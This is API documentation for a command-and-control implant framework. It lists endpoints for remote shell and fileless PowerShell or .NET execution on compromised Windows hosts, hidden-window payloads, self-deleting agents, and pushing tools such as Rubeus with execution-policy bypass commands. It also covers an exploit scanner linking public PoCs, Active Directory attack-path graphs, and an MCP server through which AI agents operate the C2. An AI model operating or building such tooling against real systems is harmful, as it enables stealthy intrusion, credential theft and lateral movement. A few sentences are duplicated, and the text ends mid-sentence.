# API contract (v0.1)

Base URL: `http://127.0.0.1:8080`

## Auth model

| Caller | Credential |
|---|---|
| Operator (panel) | `Authorization: Bearer <JWT>` from `/api/auth/login` |
| AI / MCP | `X-API-Key: <MCP_API_KEY>` |

Agents do not use the REST surface at all. They speak the binary frame protocol
on listener ports (`docs/PROTOCOL.md`).

JWTs are HS256 with a 12 h TTL. `MCP_API_KEY` is an opaque random value compared
in constant time. Errors are `{"error":"<message>"}` with 4xx status.
HOUND GRAPH routes (`/api/hound/*`) accept either credential, except approval
decisions and MCP policy changes, which are operator-JWT only (`X-API-Key` → 401).

---

## Public

### `GET /api/health`

```json
{ "ok": true, "service": "c2-core", "version": "0.1.0", "time": 1760000000000 }
```

### `POST /api/auth/login`

```json
{ "username": "admin", "password": "..." }
```

`200` -> `{ "token": "...", "user": "admin", "expires_in": 43200 }`.
`401` on bad credentials, audited as `login_failed`.

### `GET /api/me` -> `{ "user": "admin" }`

---

## Sessions

A session is created by the first HELLO for a payload tag. `sid` is 32 hex chars
(16 bytes) and is also the session id carried in every frame header.

### `GET /api/sessions`

```json
{
  "sessions": [{
    "sid": "6f1c...9a",
    "payload_tag": "0011223344556677",
    "hostname": "WS01",
    "username": "CORP\\alice",
    "domain": "CORP",
    "os": "Windows 11 (build 22631)",
    "arch": "x64",
    "pid": 4242,
    "ppid": 1337,
    "integrity": "medium",
    "ips": ["10.0.0.15"],
    "transport": "https",
    "sleep": 10,
    "jitter": 20,
    "first_seen": 1760000000000,
    "last_seen": 1760000300000,
    "alive": true,
    "online": true,
    "note": ""
  }],
  "count": 1
}
```

`online` = `alive` and `last_seen` within the last 12 s. Liveness is driven by
the agent's terminal worker, which sends a Terminal frame about every 4 s even
when no shell is open (the core holds an idle frame for at most 4 s), so
`last_seen` advances on that cadence regardless of the beacon `sleep`. Three
missed heartbeats mark the session offline; the 1 s sweeper emits one
`session_offline` event (`sid=... host=... silent_ms=...`) on the online ->
offline edge, and the next check-in emits `session_online`. `alive=false` is an
operator disconnect: core queues a `disconnect` task and keeps the record
locked. A beacon that still arrives for a locked session (the agent slept past
the ack deadline) is answered with a synthetic `disconnect` task and `last_seen`
stays frozen, so the process exits instead of beaconing on as a zombie.

### `GET /api/sessions/{sid}` -> `{ "session": { ... } }`

### `PATCH /api/sessions/{sid}`

```json
{ "sleep": 15, "jitter": 30, "alive": true, "note": "dc01 jump host" }
```

All fields optional. `sleep` 1..3600, `jitter` 0..90, `note` <= 512 bytes.
Cadence changes are pushed in the next TASK frame; the agent applies them and
echoes them back in `meta` on the following beacon, which updates the record.

`alive` drives the panel's reconnect / disconnect actions and maps to agent
lifecycle tasks. The panel keeps reconnect and disconnect dimmed and inert
while the session is offline (`online=false`); the API itself still accepts
both values, so scripts and MCP can re-arm a locked or offline record.

- `{ "alive": false }` disconnects the session by killing the agent. When the
  session is online, core queues a `disconnect` task and waits up to one
  worst-case beacon interval plus 2.5 s (capped at 20 s) for the agent to ack
  it. The agent flushes its closing beacon and exits; nothing is left running
  and no connection remains, but the executable stays on disk so the same
  payload can be started again. Core then sets `alive=false`; the session record
  stays locked (beacons answered with `409`, terminal frames rejected). A
  session that is already offline is locked without a task. Audited as
  `session_disconnect` with `agent_killed=ok|timeout` when a task was attempted.
- `{ "alive": true }` reconnects the session by restarting the agent. Core
  re-arms the switch first:
  - on an online session, core queues a `resume` task and waits up to one
    worst-case beacon interval plus 2.5 s (capped at 20 s). The running agent
    claims it, spawns a fresh detached `--resume <sid>` replacement (no console
    window) and exits; the new process HELLOs with `"resume_sid": "<sid>"`, so
    core reuses the same session record and replaces `pid` / `last_seen`.
  - on a locked (`alive=false`) or offline record there is no agent to signal,
    so no task is queued. Re-arming unlocks the record; starting the same
    executable/payload on the target again makes its HELLO reuse this session
    record (the newest session with the same payload tag and hostname) and
    brings it back online with a fresh pid.
  Audited as `session_reconnect` with `restarted=ok|timeout` for the online
  restart or `rearmed=ok` for a locked/offline record.

Response: `{ "session": { ... }, "agent_killed": <bool>, "restarted": <bool> }`.
`agent_killed` is true only when a `disconnect` task was acknowledged as done;
`restarted` is true only when an online session shows a new `pid` from a
resumed agent's HELLO before the wait expired. `session_disconnect` /
`session_reconnect` are recorded in addition to the usual `session_config`
event.

### `DELETE /api/sessions/{sid}`

Removes the session record with its tasks and task blobs and drops any in-memory
terminal state. `404` when the session is unknown. Audited as `session_remove`.

An online session (`alive` and `last_seen` within 12 s) is killed first: core
queues a `selfdestruct` task, wakes the waiting beacon, and waits up to one
worst-case beacon interval (`sleep` + `jitter`) plus 2.5 s (capped at 20 s) for
the agent to answer. The agent terminates its process and deletes its own
executable on disk from a `cmd.exe /d /c` started with `CREATE_NO_WINDOW` only
(no `DETACHED_PROCESS`): `cmd.exe`, its `conhost.exe` and the `ping.exe` delay
share one hidden console, so no window appears on the target desktop. Core then
deletes the record regardless and returns
`{ "ok": true, "self_destruct": true, "delivered": <bool> }`. The event detail
carries `self_destruct=ok` or `self_destruct=timeout`.

An offline session, locked (`alive=false`) or not, has no reachable process:
disconnect already killed the agent (its executable is still on the target, and
with no running process nothing can delete it), so the record and tasks are
deleted immediately and the response is
`{ "ok": true, "self_destruct": false, "delivered": false }`. A late beacon from
a locked session gets a synthetic `disconnect` task in reply so a zombie process
exits; running the payload again on the target revives the same session record
when the payload tag and hostname match, or creates a new session otherwise.

### `POST /api/sessions/{sid}/tasks`

```json
{ "type": "shell", "args": { "cmd": "whoami /priv" } }
```

`201` -> `{ "task": { ... } }`. The task is stored as `queued`, every idle beacon
waiting on that session is woken immediately, and the next beacon claims it.

Validation is per type, at the API edge. A request that fails validation never
reaches the wire:

| type | required args | optional args |
|---|---|---|
| `sysinfo`, `whoami`, `pwd`, `env`, `drives`, `netstat`, `exploits`, `monitors`, `clipboard_get`, `exit`, `selfdestruct`, `disconnect`, `resume` | - | - |
| `ps` | - | - (returns JSON, below) |
| `screenshot` | - | `monitor` (display index 0..31; omitted = full virtual desktop) |
| `shell`, `powershell` | `cmd` (1..8192) | `timeout_ms` 1000..600000 |
| `exec` | `path` (1..1024) | `args` (<=4096), `timeout_ms` 0..600000 |
| `mem_exec` | `mode` (`powershell` or `assembly`), `payload` (1..4 MiB) | `args` (<=64 strings, 32768 chars total), `timeout_ms` 1000..600000 |
| `ls` | - | `path` (<=1024) |
| `lsjson` | - | `path` (<=1024) |
| `cat` | `path` | `max` 1..4 MiB, `offset` >= 0 |
| `cd`, `rm`, `mkdir` | `path` | - |
| `mv`, `cp` | `from`, `to` | - |
| `download` | `path` | `offset` >= 0, `len` 1..4 MiB |
| `upload` | `path`, `data` (base64 <= 8 MB) | `offset` >= 0, `append` 0/1 |
| `kill` | `pid` (integer) | - |
| `clipboard_set` | `data` (<= 1 MB) | - |
| `sleep` | `seconds` 1..3600 | `jitter` 0..90 |
| `killdate` | `ts` (epoch ms, 0 clears) | - |
| `reg` | `op` query/set/delete, `hive`, `key` | `value`, `data` (set), `kind` (string/dword/qword) |
| `push` | `path` (1..1024), `offset` (>= 0), `total` (1..67108864), `data` (base64 chunk <= 900 KB), `final` | `sha256` (64 hex, required when `final` is true) |

Total `args` size is capped at 12 MB. The task serializer in API responses
replaces any `args.data` or `args.payload` string longer than 256 chars with
`<N chars>` so bulk uploads and in-memory payloads are not echoed back on every
task poll. Tasks queued by
`push-tool` go one step further: their base64 chunk lives out of band (keyed by
task id, deleted when the chunk completes or expires) and `data` is attached
only to the `TASK` frame delivered to the agent, so their API records carry just
the chunk metadata (`path`, `offset`, `total`, `final`, `sha256`). A `push`
task queued by hand through the tasks route still carries `args.data` directly.

`lsjson` returns structured JSON instead of a formatted listing:

```json
{
  "path": "C:\\Windows\\System32",
  "parent": "C:\\Windows",
  "total": 5097,
  "truncated": true,
  "entries": [
    { "name": "drivers", "dir": true,  "size": 0,      "mtime": 1760000000000, "hidden": false },
    { "name": "ntdll.dll", "dir": false, "size": 2021920, "mtime": 1760000000000, "hidden": false }
  ]
}
```

`mem_exec` runs without touching disk: `payload` is a PowerShell script (UTF-8)
when `mode` is `powershell`, or the base64 of a managed `.exe`/`.dll` when `mode`
is `assembly`. The agent pipes it over stdin to a hidden `powershell.exe`
bootstrap (`-EncodedCommand`), which decodes it in memory (`ScriptBlock::Create`
or `Assembly.Load` + `EntryPoint.Invoke`); `args` become positional script
arguments or `Main(string[])` arguments. The result ends with `[exit=N]` (plus
` timeout` when `timeout_ms` fires).

`ps` returns structured JSON rather than text:

```json
{
  "procs": [
    { "pid": 4, "ppid": 0, "user": "NT AUTHORITY\\SYSTEM", "name": "System",
      "cpu": 0.0, "mem_kb": 148, "status": "running" }
  ],
  "truncated": false,
  "icons": { "explorer.exe": "<base64 PNG>", "@generic": "<base64 PNG>" }
}
```

`cpu` is a normalized percentage sampled over a 400 ms window, `mem_kb` the
process working set in kilobytes, and `status` one of `running`, `sleeping`,
`suspended`, or `unknown`. Up to 3000 processes are returned. `icons` carries a
small 16×16 PNG per executable (cached on the agent, 220 KB budget); the agent
drops the whole icon map if the JSON would exceed 500 KB.

`exploits` runs the host exploit scanner and returns a JSON report:

```json
{
  "scanner": "strikehound-exploit-scan",
  "version": 2,
  "data_revision": "2026-12-20",
  "generated_at": 1797725401129,
  "host": { "hostname": "WS01", "os": "Windows 11 Pro 24H2 (build 26100.7000)", "build": "26100.7000",
            "build_number": 26100, "ubr": 7000, "server": false, "domain_controller": false, "...": "..." },
  "summary": {
    "severity": { "critical": 1, "high": 3, "medium": 2, "low": 1, "info": 0, "total": 7 },
    "kind": { "privesc": 3, "lateral": 3, "defense": 1, "total": 7 },
    "source": { "cve": 4, "check": 3, "total": 7 }
  },
  "findings": [
    { "id": "CVE-2025-62215", "source": "cve", "name": "Windows kernel race condition",
      "sev": "high", "kind": "privesc",
      "detail": "Race condition and double free in the Windows kernel: ...",
      "evidence": "build 26100.7000 < fixed 26100.7092",
      "action": "Patch to the fixed build.",
      "poc": "https://github.com/abrewer251/CVE-2025-62215_Windows_Kernel_PE" }
  ],
  "notes": []
}
```

`source` is `check` for the live configuration checks (`CFG-*`: UAC, AlwaysInstallElevated,
autologon, WDigest, LSA protection, NTLMv1, SMB signing/SMBv1, LLMNR/NetBIOS/mDNS, RDP NLA,
WinRM, firewall, Defender, PowerShell 2.0, unquoted service paths, weak service DACLs,
writable PATH entries, unattend files, LAPS, null sessions, cached logons, Credential Guard,
token privileges, Print Spooler, patch lag, OS support floor) and `cve` for the fixed-build
rules. `kind` is the route: `privesc` (local escalation to SYSTEM/administrator), `lateral`
(network-reachable or credential-theft path used to move or take over another host) or
`defense` (posture gap without a direct escalation path). CVE rules only fire when the
host's servicing branch is in the vendor's affected list and its UBR is below the minimum
fixed build for that branch; branch 26100 is split into Windows 11 24H2 (client) and
Windows Server 2025 (server), branches 6002/7600 fall back to their successor line, and
verify-only rules (Outlook, Exchange Server, .NET Framework) report the installed component
because their fixes ship outside the OS build. `CFG-OS-EOL` marks a build absent from the December 2026
servicing list. `notes` lists skipped checks (for example a service manager that could not
be opened). `poc` is the verified public GitHub exploit or technique reference for the
finding (checked 2026-12-20 against nomi-sec/PoC-in-GitHub and GitHub repository search);
it is an empty string when no public PoC is known, and the panel then offers a GitHub search
for the finding id. The panel's exploit scanner tab renders the same report.

`total` is the number of entries read; `entries` is capped at 5000 after a
directories-first, case-insensitive sort, and `truncated` says whether the cap
was hit.

`push` writes one chunk of a file at an explicit byte offset: `offset == 0`
creates/truncates the file, later offsets open it for writing and seek. The
chunk's raw bytes are `base64_decode(data)`; they must not overrun `total`, and
when `final` is true the chunk must end exactly at `total`. The final chunk
truncates the file to `total`, re-reads the whole file from disk and verifies
its SHA-256 against `sha256`, answering `verified <sha256> <total> bytes -> <path>`
or failing with `sha256 mismatch: ...`. Offsets make the write idempotent if a
beacon is retried. `POST /api/sessions/{sid}/push-tool` builds runs of these
tasks for a catalog tool; operators rarely queue `push` by hand.

---

## Tasks

### `GET /api/tasks?session_id={sid}&limit=200`

Newest first, `limit` 1..1000.

### `GET /api/tasks/{id}` -> `{ "task": { ... } }`

```json
{
  "id": "uuid",
  "session_id": "6f1c...9a",
  "type": "shell",
  "args": { "cmd": "whoami" },
  "status": "done",
  "result": "corp\\alice\n[exit=0]",
  "error": "",
  "created_by": "admin",
  "created_at": 1760000000000,
  "sent_at": 1760000001000,
  "completed_at": 1760000002000
}
```

State machine: `queued` -> `sent` -> `done` | `error`.

A `sent` task whose session has been quiet for three of that session's worst-case
beacon intervals (sleep plus jitter, with a 60 s floor per interval) is moved to
`error` with `agent offline: no result within Ns of delivery`: the result cannot
arrive, and leaving it in `sent` would make the panel poll forever. `queued`
tasks are never expired — they belong to an agent that may still return.
`exit`, `selfdestruct`, `disconnect` and `resume` are not affected in practice:
the agent flushes their result on one last beacon before it exits or restarts,
and core answers that closing beacon immediately instead of holding it in the
task long-poll.

Binary results (screenshot JPEG, file chunks) are stored as `b64:<base64>` so the
panel can tell them apart from text. Text results are capped at 512 KB, binary
at 4 MB.

---

## Listeners

`kind` is `tls` (HTTPS beacon + WSS on one port, self-signed cert generated at
first use under `/data/certs`) or `tcp` (raw frames).

### `GET /api/listeners`

```json
{
  "listeners": [{
    "id": "uuid",
    "name": "tls-8443",
    "kind": "tls",
    "bind_host": "0.0.0.0",
    "bind_port": 8443,
    "callback_host": "203.0.113.10",
    "status": "running",
    "running": true,
    "created_at": 1760000000000
  }]
}
```

### `POST /api/listeners`

```json
{ "name": "tls-8443", "kind": "tls", "bind_host": "0.0.0.0",
  "bind_port": 8443, "callback_host": "203.0.113.10", "autostart": true }
```

`autostart` defaults to true. If the bind fails the listener is still created with
`status=error` and the response carries a `warning` field, so the operator can fix
the port instead of retyping the record.

### `POST /api/listeners/{id}/start` | `POST /api/listeners/{id}/stop`

Returns the updated listener. `start` fails with `400` and the bind error when the
port is taken or the cert cannot be produced.

### `DELETE /api/listeners/{id}`

Stops it first, then removes the record. Running listeners are restarted on core
boot from the `status=running` rows.

---

## Payloads

### `GET /api/payloads`

```json
{
  "payloads": [{
    "id": "uuid",
    "tag": "0011223344556677",
    "name": "strikehound",
    "endpoints": [
      { "kind": "https", "host": "203.0.113.10", "port": 8443,
        "path": "/api/v2/beacon", "tls": true },
      { "kind": "tcp", "host": "203.0.113.10", "port": 4445, "path": "", "tls": false }
    ],
    "sleep": 10,
    "jitter": 20,
    "kill_date": 0,
    "tls_verify": false,
    "hidden_console": false,
    "password_protected": false,
    "filename": "strikehound.exe",
    "size": 142336,
    "sha256": "...",
    "created_by": "admin",
    "created_at": 1760000000000,
    "download": "/api/payloads/<id>/download"
  }],
  "template": true
}
```

`template` reports whether the agent EXE the builder patches exists on disk.

### `POST /api/payloads`

```json
{
  "name": "strikehound",
  "endpoints": [
    { "kind": "https", "host": "203.0.113.10", "port": 8443, "path": "/api/v2/beacon" },
    { "kind": "wss",   "host": "203.0.113.10", "port": 8443, "path": "/ws" },
    { "kind": "tcp",   "host": "203.0.113.10", "port": 4445 }
  ],
  "sleep": 10,
  "jitter": 20,
  "kill_date": 0,
  "tls_verify": false,
  "hidden_console": false,
  "password": ""
}
```

Payloads are built clean: there is no build-time tool selection. The artifact
is exactly the patched agent template, and tools are streamed on demand to a
live session afterwards (`POST /api/sessions/{sid}/push-tool`). For
compatibility the route accepts `"tools": []` and nothing else — a non-empty
`tools` array or any `tool_dir` is rejected with `400`.

Rules enforced by the builder:

- 1..8 endpoints; `kind` in `https|wss|tcp`; host 1..253 chars without spaces or
  path separators; port 1..65535; path starts with `/` (ignored for tcp); no two
  endpoints with the same `kind`+`host`.
- Defaults applied when `path` is empty: `/api/v2/beacon` for https, `/ws` for wss.
- `sleep` 1..3600, `jitter` 0..90.
- `password` 4..128 chars. When set, PBKDF2-HMAC-SHA256(password, 16-byte salt,
  210000 iterations) replaces the random 32-byte PSK as the traffic key. The salt,
  iteration count and a verifier are stored server-side; the password itself is
  neither in the database nor in the artifact.
- `hidden_console` patches the PE optional header subsystem field to
  `IMAGE_SUBSYSTEM_WINDOWS_GUI` (2). Entry point stays `mainCRTStartup`.
- `tools` must be absent or `[]`; `tool_dir` must be absent (see above).
- The patched config JSON must fit the 8192-byte slot (real artifact: ~350 bytes).

The builder copies the template, applies both patches, writes `RCCFG2!` +
version + length + JSON, saves `/data/payloads/<tag>.exe`, and records tag, PSK
(32 random bytes hex, or the PBKDF2-derived key when a password was set),
SHA-256 and size. `201` -> `{ "payload": { ... } }`.

### `POST /api/payloads/{id}/verify`

```json
{ "password": "..." }
```

`200` -> `{ "ok": true|false }`. `400` when the payload has no password. Constant
time comparison against the stored verifier; both outcomes are audited as
`payload_verify ok|fail`. This is the only recovery path when the plaintext is
lost — the verifier is one-way.

### `GET /api/tools`

```json
{
  "dir": "/opt/tools",
  "tools": [{
    "id": "getuserspns",
    "name": "GetUserSPNs",
    "description": "Kerberoastable SPN scan over LDAP...",
    "entry": "getuserspns.ps1",
    "run": "powershell -NoP -ExecutionPolicy Bypass -File \"{dir}\\getuserspns.ps1\" -Domain {domain}",
    "artifact": "getuserspns.ps1",
    "source": "",
    "ref": "built-in",
    "license": "",
    "size": 2741,
    "files": [{ "rel": "getuserspns.ps1", "size": 2741, "sha256": "..." }],
    "available": true,
    "reason": ""
  }]
}
```

The directory is rescanned per request, so dropping a file plus `manifest.json`
into `tools/<id>/` on the core host adds or repairs an entry without a restart.
`artifact` names the single file that gets pushed; `source` / `ref` record the
pinned upstream repo and tag or commit, `license` is the upstream license when
known. A manifest can also carry `"unavailable": "<reason>"` (for example
`forestdruid`, a commercial product with no public release); such an entry stays
in the listing with `available: false` and `reason` set. When a file named in
the manifest's `requires` is missing, `available` is false and `reason` names the
path to fix.

### `POST /api/sessions/{sid}/push-tool`

Push one catalog tool through the session's live beacon to a path on the target.
No payload rebuild and no tool embedded at build time.

```json
{ "tool": "rubeus", "path": "C:\\Windows\\Temp\\" }
```

- `tool` (required): an id from `/api/tools` whose `available` is true.
- `path` (optional): absolute Windows drive path (`C:\...`) or UNC path
  (`\\server\share\...`), <= 240 chars, no control characters and no `.` or `..`
  segments. A trailing `\` or `/` appends the artifact's filename. Omitted or
  empty means `C:\ProgramData\rc\tools\<artifact>`.

The core splits the artifact into 512 KB raw chunks (`<= 900 KB` base64), queues
one `push` task per chunk in order (each names the path, byte `offset`, full
`total`, base64 `data`, and `sha256`; only the last has `final: true`) and wakes
the engine so the next beacon picks them up immediately. Task batches are capped
at 16 tasks / 6 MB of args per claim, so a multi-chunk push drains across
beacons without starving other queued work (the first task of a batch always
fits). Total artifact size is capped at 64 MB.

`201`:

```json
{
  "ok": true,
  "push": {
    "sid": "6f1c...9a",
    "tool": "rubeus",
    "name": "Rubeus",
    "path": "C:\\Windows\\Temp\\Rubeus.exe",
    "size": 471040,
    "sha256": "aaeb69f9...",
    "chunks": 1,
    "task_ids": ["<uuid>"],
    "first_task": "<uuid>",
    "last_task": "<uuid>"
  }
}
```

Watch `last_task` (or every id in `task_ids`) via `/api/tasks/{id}`: each chunk
reports `chunk <offset>+<len>/<total>` and the final one reports
`verified <sha256> <total> bytes -> <path>` after re-reading the file on disk.
`404` unknown session or tool, `400` tool not usable (with its `reason`) or a
rejected path, `413` artifact over 64 MB. Audited as `push_tool`.

### `GET /api/payloads/{id}/download`

`application/octet-stream` with `Content-Disposition: attachment`. Authenticated,
so the panel fetches it with the bearer token and saves a blob.

### `DELETE /api/payloads/{id}`

Deletes the artifact from disk and the row. Sessions already running from it keep
their PSK only in memory and in the payload row; deleting the row kills their
ability to beacon. Keep payloads alive while their sessions are live.

---

## MCP

### `GET /api/mcp/bundle`

Operator auth. Returns the configs another agent harness needs to attach to this
stack's MCP server. The configs carry no secret: the `strikehound-mcp` container already
holds `C2_API_KEY`, and `:8081` is published on loopback only.

```json
{
  "service": "strikehound-mcp",
  "version": "0.1.0",
  "transport": "streamable-http",
  "url": "http://127.0.0.1:8081/mcp",
  "c2_url": "http://127.0.0.1:8080",
  "configs": {
    "http": { "mcpServers": { "strikehound": { "type": "http", "url": "http://127.0.0.1:8081/mcp" } } },
    "opencode": { "$schema": "https://opencode.ai/config.json",
                  "mcp": { "strikehound": { "type": "remote", "url": "http://127.0.0.1:8081/mcp", "enabled": true } } },
    "stdio_docker": { "mcpServers": { "strikehound": { "command": "docker",
                     "args": ["exec", "-i", "strikehound-mcp", "node", "dist/index.js", "--stdio"] } } }
  },
  "notes": ["streamable HTTP endpoint served by the strikehound-mcp container", "..."]
}
```

`url` comes from `MCP_PUBLIC_URL` (compose derives it from `BIND_ADDR`, default
`127.0.0.1`), `c2_url` from `C2_PUBLIC_URL`. The `strikehound-mcp` container's own
`GET /health` (proxied by the panel nginx at `/mcp-health`) returns
`{ok, service, version, tools, tool_names}` where `tools` is the registered tool
count and `tool_names` lists them.

---

## Events

### `GET /api/events?limit=100`

```json
{
  "events": [{
    "ts": 1760000000000,
    "actor": "admin",
    "action": "queue_task",
    "detail": "sid=6f1c... task=... type=shell"
  }]
}
```

Actors are `admin`, `mcp`, `system`, or `agent:<sid>`. Actions include `login`,
`login_failed`, `checkin`, `hello_reject`, `proto_reject`, `queue_task`,
`task_expired`, `session_config`, `push_tool`, `listener_create|start|stop|delete|restore_failed`,
`payload_build|download|delete|verify`,
`session_config|session_disconnect|session_reconnect|session_remove`,
`session_offline|session_online|session_lock_enforced` (emitted by `system`).

---

## HOUND GRAPH

AD graph data is owned by the C2. SharpHound ZIP archives are parsed locally into
`c2.db` (`hg_objects`, `hg_edges`, `hg_findings`, `hg_imports`); no BloodHound CE
application, Neo4j, Postgres, or other external graph service is required. The
live HOUND Client registry from the C2 session store is joined on top of stored
AD objects at read time.

- Auth: operator JWT or `X-API-Key`; `POST /api/hound/approvals/{id}/decide`,
  `PATCH /api/hound/mcp/policy/{tool}` and `POST /api/hound/data/clear` are JWT-only.
- Panel and MCP read and write graph data only through these routes.
- Read bounds: `load_snapshot` reads at most `kMaxGraphNodes=25000` objects and
  `kMaxGraphEdges=100000` edges; `GET /api/hound/graph` additionally caps its
  response to the requested `limit` (max 4000). SharpHound `*Raw` ACL bookkeeping
  edges (`OwnsRaw`, `WriteOwnerRaw`) are dropped during ingest.
- Uploads: 256 MB cap (nginx `client_max_body_size 256m`, core payload limit;
  larger bodies get 413). Only SharpHound `.zip` archives are accepted; the core
  opens the archive in-process (zlib inflate for deflated entries, bounds-checked,
  ZIP64/encrypted archives rejected) and replaces the stored graph atomically.
- Object ids are SharpHound/BloodHound `objectId`s (SIDs `S-1-5-21-...`, DNs for
  OUs and containers, `S-1-5-21-...-<rid>` for local groups). `{id}` routes also
  accept a SAM account, name, display name or computer `host_key` when it resolves
  unambiguously. Computer client status is computed live from C2 sessions and never
  written to the graph tables.
- Metadata tables (`hg_imports`, `hg_audit`, `hg_approvals`, `hg_tool_policy`,
  `hg_meta`) live beside the graph tables in `c2.db`.

### `GET /api/hound/status`

```json
{
  "data_source": "SharpHound (local)",
  "provider": { "connected": true, "name": "Local SharpHound store", "product_edition": "C2 embedded",
                "server_version": "", "url": "" },
  "loaded": true,
  "last_import": { "id": "imp_de744d8cc6404b58", "filename": "wrapped-v6.zip",
                   "source_type": "zip", "sha256": "aa1b...d92e03", "status": "done",
                   "error": "", "actor": "admin", "size_bytes": 14059,
                   "files_total": 8, "files_ok": 8, "objects_count": 21, "edges_count": 48,
                   "findings_count": 10, "started_at": 1797822939148,
                   "finished_at": 1797822989699, "started_time": "2026-12-21T03:15:39Z",
                   "finished_time": "2026-12-21T03:16:29Z" },
  "last_updated": 1797822989699,
  "last_updated_time": "2026-12-21T03:16:29Z",
  "sha256": "aa1b...d92e03",
  "objects": 117, "edges": 772, "findings": 22, "computers": 5, "domains": 8,
  "objects_by_kind": { "Computer": 5, "Container": 23, "Domain": 8, "GPO": 7,
                       "Group": 48, "LocalGroup": 4, "OU": 2, "User": 20 }
}
```

`objects`, `edges`, `findings` and `objects_by_kind` are recomputed from the stored
graph (`findings` is computed at read time). `provider.connected: true`.
`last_import` is the newest `hg_imports` row, while `last_updated`/`sha256` come
from the newest row with `status:"done"`.

### `GET /api/hound/imports?limit=50`

`{ "imports": [ import... ], "count": N }`, newest first (`limit` 1-200). Rows are
the C2's own `hg_imports` metadata. Local ingest finishes before the route returns,
so rows are `done` or `error`; `files_total`/`files_ok` count ZIP entries read,
and `objects_count`/`edges_count`/`findings_count` report what the import stored.

### `POST /api/hound/imports`

Accepted bodies (SharpHound `.zip` only):

| Content-Type / body | Shape |
|---|---|
| Raw zip | `application/zip` (or any body starting with `PK`), `?filename=dir.zip` or `X-Filename` header; default `upload.zip` |
| JSON wrapper, blob | `{"filename":"dir.zip","content_base64":"UEsDB..."}`; base64 may contain whitespace and omit padding |

Anything else is rejected:

- loose JSON wrapper `{"filename":"loose","files":[...]}` ->
  `400 {"error":"SharpHound ZIP archives only; loose JSON files are not supported"}`;
- non-zip bytes -> `400` (or the parser's error), recorded in `hg_imports` with
  `status:"error"`.

The core parses the archive synchronously: it reads SharpHound v3 flat JSON and
v4+ `data`-wrapped datasets (users, computers, groups, domains, OUs, GPOs,
containers, sessions, local groups, user rights, ACLs, delegation, trusts, GPLinks,
SID history, primary groups), builds stub objects for relationship hints, computes
findings, then calls `replace_graph`. Response:

```json
{ "ok": true,
  "import": { "id": "imp_de744d8cc6404b58", "filename": "wrapped-v6.zip",
              "source_type": "zip", "status": "done", "error": "", "actor": "admin",
              "size_bytes": 14059, "sha256": "aa1b...d92e03",
              "files_total": 8, "files_ok": 8, "objects_count": 21, "edges_count": 48,
              "findings_count": 10, "started_at": 1797822939148, "finished_at": 1797822939699,
              "started_time": "2026-12-21T03:15:39Z", "finished_time": "2026-12-21T03:15:39Z" },
  "warnings": [], "objects": 21, "edges": 48, "findings": 10 }
```

### `POST /api/hound/data/clear`

Operator-initiated data deletion. JWT-only (an `X-API-Key` caller gets `403`). No
request body is required. The core deletes every row from `hg_objects`, `hg_edges`,
`hg_findings` and `hg_imports`, appends one `delete_data` entry to `hg_audit`, and
returns:

```json
{ "ok": true, "source": "SharpHound (local)",
  "cleared": { "graph": true, "import_history": true, "c2_imports": true } }
```

The wipe is permanent. Sessions, tasks, credentials and the MCP policy/audit
tables are untouched.

### `GET /api/hound/graph`

Query: `kinds` (CSV: `User,Computer,Group,GPO,OU,Domain,Container,LocalGroup,...`),
`limit` (default 1500, max 4000), `domain`, `q` (name / display name / SAM / SID /
host key substring), `center` (object id or resolvable name) with `depth` (1–4,
default 2). Without `center` the whole BloodHound snapshot is filtered and capped;
with `center` the neighbourhood up to `depth` hops is returned. `*Raw` edges are
never included.

```json
{ "nodes": [ { "id": "S-1-5-21-...-1204", "kind": "Computer", "name": "WIN10.TESTLAB.LOCAL",
               "label": "WIN10.TESTLAB.LOCAL", "short_name": "WIN10",
               "sam": "", "domain": "TESTLAB.LOCAL", "host_key": "win10.testlab.local",
               "highvalue": false, "client_status": "NOT REGISTERED", "client_online": false } ],
  "edges": [ { "src": "S-1-5-21-...-512", "dst": "S-1-5-21-...-1104", "rel": "GenericAll",
               "category": "acl", "props": { "isacl": true, "isinherited": false } } ],
  "truncated": false, "node_count": 1, "edge_count": 0, "total_objects": 117,
  "total_edges": 772, "computer_count": 1, "center": null, "depth": 2,
  "generated_at": 1797821941000 }
```

Only edges whose endpoints are both included appear in `edges`. `center` is `null`
when not used; an unknown center is 404.

### `GET /api/hound/objects?q=&kind=&domain=&highvalue=1&limit=25&offset=0`

Case-insensitive search over name, display name, SAM, id, description, host key and
properties, evaluated on the local SharpHound snapshot. Search is case-insensitive over name, display name, SAM, id, description, host key and properties. `kind` is canonicalised. `kind` is canonicalised
(`user` → `User`, `ou` → `OU`, …); `highvalue=1` or `true` restricts to high-value /
tier-zero objects (BloodHound `isTierZero`, Domains, well-known privileged group
RIDs/names). `limit` 1–500.

```json
{ "objects": [ { "id": "S-1-5-21-...-2116", "kind": "User", "name": "ADMIN@TESTLAB.LOCAL",
                 "label": "ADMIN", "short_name": "ADMIN", "sam": "",
                 "domain": "TESTLAB.LOCAL", "host_key": "", "description": "",
                 "highvalue": true, "enabled": true, "props": { "name": "ADMIN@TESTLAB.LOCAL", "..." : "..." },
                 "first_seen": 0, "last_seen": 1797822989699 } ],
  "total": 1, "limit": 25, "offset": 0 }
```

Properties are stored by the local SharpHound parser with lowercased keys.
Computer rows also carry `client_status` and `client_online`.

### `GET /api/hound/objects/{id}`

Full record for one object (404 when not found or ambiguous).

```json
{ "object": { "...": "object fields above" },
  "client": { "status": "NOT REGISTERED", "registered": false, "online": false,
              "host_key": "win10.testlab.local", "reason": "no HOUND Client session for this host key",
              "last_seen": 0, "last_seen_time": "", "session": null },
  "client_status": "NOT REGISTERED",
  "groups":   [ { "id": "...", "kind": "Group", "name": "...", "label": "HELPDESK", "...": "..." } ],
  "members":  [ "...MemberOf inbound (populated for Groups)" ],
  "sessions": [ { "computer": { "...": "node summary" }, "user": { "...": "node summary" }, "rel": "HasSession" } ],
  "control":  [ { "direction": "out", "rel": "GenericAll", "other": { "...": "node summary" }, "props": {} } ],
  "relationships": { "outbound": [ { "src": "...", "dst": "...", "rel": "...", "category": "...",
                                    "props": {}, "direction": "out", "other": { "...": "node summary" },
                                    "explanation": "full control over the target object" } ],
                    "inbound": [ "..." ], "outbound_total": 5, "inbound_total": 4, "truncated": false },
  "findings": [ { "id": "...", "kind": "admin_path_to_highvalue", "title": "...", "severity": "high",
                  "subject_id": "...", "subject_name": "...", "subject_kind": "User",
                  "summary": "...", "explanation": "...", "evidence": {}, "created_at": 0 } ],
  "summary": "User ADMIN — 5 outbound / 4 inbound relationships, 2 finding(s)",
  "generated_at": 1797821941000 }
```

`client` and `client_status` are `null` for non-Computers. `control` collects
